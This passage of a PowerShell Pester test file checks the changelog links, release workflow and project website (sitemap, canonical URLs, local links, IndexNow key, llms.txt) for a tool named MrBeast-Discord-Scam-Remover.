    It 'surfaces the changelog in the README and release notes' {
        $readmeContent = Get-Content -LiteralPath $readme -Raw
        $readmeContent | Should -Match '\[Changelog\]\(CHANGELOG\.md\)'
        $releaseWorkflow = Get-Content -LiteralPath (Join-Path $root '.github\workflows\release.yml') -Raw
        $releaseWorkflow | Should -Match 'CHANGELOG\.md'
        $releaseWorkflow | Should -Match 'body_path: \$\{\{ runner\.temp \}\}/release-notes\.md'
        $releaseWorkflow | Should -Not -Match 'generate_release_notes'
    }
}

Describe 'Website' {

    It 'lists every public page in the sitemap' {
        $sitemap = Get-Content -LiteralPath (Join-Path $docs 'sitemap.xml') -Raw
        foreach ($page in Get-ChildItem -LiteralPath $docs -Filter *.html) {
            $loc = if ($page.Name -eq 'index.html') {
                'https://pace1337.github.io/MrBeast-Discord-Scam-Remover/'
            } else {
                'https://pace1337.github.io/MrBeast-Discord-Scam-Remover/' + $page.Name
            }
            $sitemap | Should -Match ([regex]::Escape($loc)) -Because "$($page.Name) should be indexable"
        }
    }

    It 'gives every page a canonical URL' {
        foreach ($page in Get-ChildItem -LiteralPath $docs -Filter *.html) {
            $text = Get-Content -LiteralPath $page.FullName -Raw
            $text | Should -Match '<link rel="canonical" href="https://pace1337\.github\.io/MrBeast-Discord-Scam-Remover/' -Because "$($page.Name) needs a canonical URL"
        }
    }

    It 'has no broken local links' {
        foreach ($page in Get-ChildItem -LiteralPath $docs -Filter *.html) {
            $text = Get-Content -LiteralPath $page.FullName -Raw
            foreach ($match in [regex]::Matches($text, 'href="([^"#]+)"')) {
                $href = $match.Groups[1].Value
                if ($href -match '^(https?:|mailto:)') { continue }
                Test-Path -LiteralPath (Join-Path $docs $href) | Should -BeTrue -Because "$($page.Name) links to $href"
            }
        }
    }

    It 'supports IndexNow with a matching key file' {
        $keyFile = Get-ChildItem -LiteralPath $docs -Filter '*.txt' |
            Where-Object { $_.BaseName -match '^[0-9a-f]{32}$' } |
            Select-Object -First 1
        $keyFile | Should -Not -BeNullOrEmpty
        (Get-Content -LiteralPath $keyFile.FullName -Raw).Trim() | Should -Be $keyFile.BaseName
    }

    It 'has an llms.txt summary that credits Pace1337' {
        $llms = Get-Content -LiteralPath (Join-Path $docs 'llms.txt') -Raw
        $llms | Should -Match 'Pace1337'
        $llms | Should -Match 'MrBeast Discord'
    }
}
